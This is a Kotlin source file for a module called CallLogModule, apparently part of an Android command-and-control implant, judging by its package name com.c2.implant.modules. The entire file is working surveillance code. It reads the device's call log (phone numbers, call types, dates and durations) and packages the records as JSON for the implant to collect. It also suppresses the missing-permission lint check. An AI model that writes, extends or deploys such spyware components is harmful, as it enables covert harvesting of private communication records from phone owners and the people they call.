package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.provider.CallLog
import kotlinx.serialization.json.*

class CallLogModule : Module {
    override val name = "calllog"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val limit = args["limit"]?.jsonPrimitive?.intOrNull ?: 200
        return try {
            val list = mutableListOf<JsonObject>()
            val cursor = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                        CallLog.Calls.DATE, CallLog.Calls.DURATION),
                null, null, CallLog.Calls.DATE + " DESC")
            cursor?.use {
                while (it.moveToNext() && list.size < limit) {
                    list.add(buildJsonObject {
                        put("number", it.getString(0) ?: "")
                        put("type", it.getInt(1))
                        put("date", it.getLong(2))
                        put("duration", it.getLong(3))
                    })
                }
            }
            buildJsonObject {
                put("status", "ok")
                put("count", list.size)
                put("calls", JsonArray(list))
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "calllog_failed:${t.message}")
            }
        }
    }
}
